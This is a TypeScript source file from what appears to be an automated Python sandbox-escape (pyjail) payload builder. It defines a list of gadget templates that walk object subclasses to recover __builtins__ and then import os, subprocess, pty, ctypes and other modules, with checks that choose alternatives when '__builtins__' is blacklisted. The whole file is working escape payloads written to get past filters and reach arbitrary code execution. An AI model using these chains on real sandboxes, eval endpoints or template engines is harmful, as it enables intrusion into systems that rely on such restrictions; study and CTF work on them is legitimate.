import type { Gadget } from '../types';

export const importGadgets: Gadget[] = [
  // === Builtins recovery via subclass walk ===
  {
    id: 'import_builtins_via_subclass',
    description: '().__class__.__bases__[0].__subclasses__() → __init__.__globals__.__builtins__',
    produces: 'builtins',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[40].__init__.__globals__['__builtins__']",
    priority: 0,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'import_builtins_via_subclass_alt',
    description: '().__class__.__mro__[1].__subclasses__() → __builtins__',
    produces: 'builtins',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__mro__[1].__subclasses__()[40].__init__.__globals__['__builtins__']",
    priority: 1,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'import_builtins_via_warning',
    description: 'WarningMessage category → __builtins__ (stable index)',
    produces: 'builtins',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[132].__init__.__globals__['__builtins__']",
    priority: 5,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'import_builtins_via_catch_warnings',
    description: 'catch_warnings → __builtins__ via _module.app',
    produces: 'builtins',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[82].__init__.__globals__['__builtins__']",
    priority: 5,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },

  // === Module imports via builtins['__import__'](name) ===
  {
    id: 'import_os_via_builtins',
    description: "builtins['__import__']('os')",
    produces: 'os_module',
    requires: { builtins: 'builtins' },
    template: "{builtins}['__import__']('os')",
    priority: 0,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'import_sys_via_builtins',
    description: "builtins['__import__']('sys')",
    produces: 'sys_module',
    requires: { builtins: 'builtins' },
    template: "{builtins}['__import__']('sys')",
    priority: 0,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'import_subprocess_via_builtins',
    description: "builtins['__import__']('subprocess')",
    produces: 'subprocess_module',
    requires: { builtins: 'builtins' },
    template: "{builtins}['__import__']('subprocess')",
    priority: 0,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'import_pty_via_builtins',
    description: "builtins['__import__']('pty')",
    produces: 'pty_module',
    requires: { builtins: 'builtins' },
    template: "{builtins}['__import__']('pty')",
    priority: 0,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'import_base64_via_builtins',
    description: "builtins['__import__']('base64')",
    produces: 'base64_module',
    requires: { builtins: 'builtins' },
    template: "{builtins}['__import__']('base64')",
    priority: 0,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'import_signal_via_builtins',
    description: "builtins['__import__']('signal')",
    produces: 'signal_module',
    requires: { builtins: 'builtins' },
    template: "{builtins}['__import__']('signal')",
    priority: 1,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'import_readline_via_builtins',
    description: "builtins['__import__']('readline')",
    produces: 'readline_module',
    requires: { builtins: 'builtins' },
    template: "{builtins}['__import__']('readline')",
    priority: 1,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'import_ctypes_via_builtins',
    description: "builtins['__import__']('ctypes')",
    produces: 'ctypes_module',
    requires: { builtins: 'builtins' },
    template: "{builtins}['__import__']('ctypes')",
    priority: 2,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'import_io_via_builtins',
    description: "builtins['__import__']('io')",
    produces: 'io_module',
    requires: { builtins: 'builtins' },
    template: "{builtins}['__import__']('io')",
    priority: 1,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'import_importlib_via_builtins',
    description: "builtins['__import__']('importlib')",
    produces: 'importlib_module',
    requires: { builtins: 'builtins' },
    template: "{builtins}['__import__']('importlib')",
    priority: 2,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },

  // === Module imports via builtins.__dict__['__import__'](name) ===
  {
    id: 'import_os_via_dict',
    description: "builtins.__dict__['__import__']('os')",
    produces: 'os_module',
    requires: { builtins: 'builtins' },
    template: "{builtins}.__dict__['__import__']('os')",
    priority: 1,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'import_subprocess_via_dict',
    description: "builtins.__dict__['__import__']('subprocess')",
    produces: 'subprocess_module',
    requires: { builtins: 'builtins' },
    template: "{builtins}.__dict__['__import__']('subprocess')",
    priority: 1,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'import_base64_via_dict',
    description: "builtins.__dict__['__import__']('base64')",
    produces: 'base64_module',
    requires: { builtins: 'builtins' },
    template: "{builtins}.__dict__['__import__']('base64')",
    priority: 1,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },

  // === Module imports via builtins.__import__(name) (module-style syntax) ===
  {
    id: 'import_os_via_builtins_module',
    description: 'builtins.__import__("os")',
    produces: 'os_module',
    requires: { builtins: 'builtins' },
    template: '{builtins}.__import__("os")',
    priority: 0,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'import_sys_via_builtins_module',
    description: 'builtins.__import__("sys")',
    produces: 'sys_module',
    requires: { builtins: 'builtins' },
    template: '{builtins}.__import__("sys")',
    priority: 0,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'import_subprocess_via_builtins_module',
    description: 'builtins.__import__("subprocess")',
    produces: 'subprocess_module',
    requires: { builtins: 'builtins' },
    template: '{builtins}.__import__("subprocess")',
    priority: 0,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'import_pty_via_builtins_module',
    description: 'builtins.__import__("pty")',
    produces: 'pty_module',
    requires: { builtins: 'builtins' },
    template: '{builtins}.__import__("pty")',
    priority: 0,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'import_base64_via_builtins_module',
    description: 'builtins.__import__("base64")',
    produces: 'base64_module',
    requires: { builtins: 'builtins' },
    template: '{builtins}.__import__("base64")',
    priority: 0,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },

  // === Builtins recovery gadgets (recover builtins when __builtins__ is blocked) ===
  {
    id: 'import_recover_builtins_subclass_globals',
    description: '().__class__.__bases__[0].__subclasses__()[133].__init__.__globals__[\'__builtins__\'] — recover builtins via subclass walk (index 133)',
    produces: 'builtins',
    requires: {},
    template: "().__class__.__bases__[0].__subclasses__()[133].__init__.__globals__['__builtins__']",
    priority: 2,
  },
  {
    id: 'import_recover_builtins_subclass_alt_index',
    description: '().__class__.__bases__[0].__subclasses__()[142].__init__.__globals__[\'__builtins__\'] — recover builtins via subclass walk (index 142)',
    produces: 'builtins',
    requires: {},
    template: "().__class__.__bases__[0].__subclasses__()[142].__init__.__globals__['__builtins__']",
    priority: 3,
  },
];
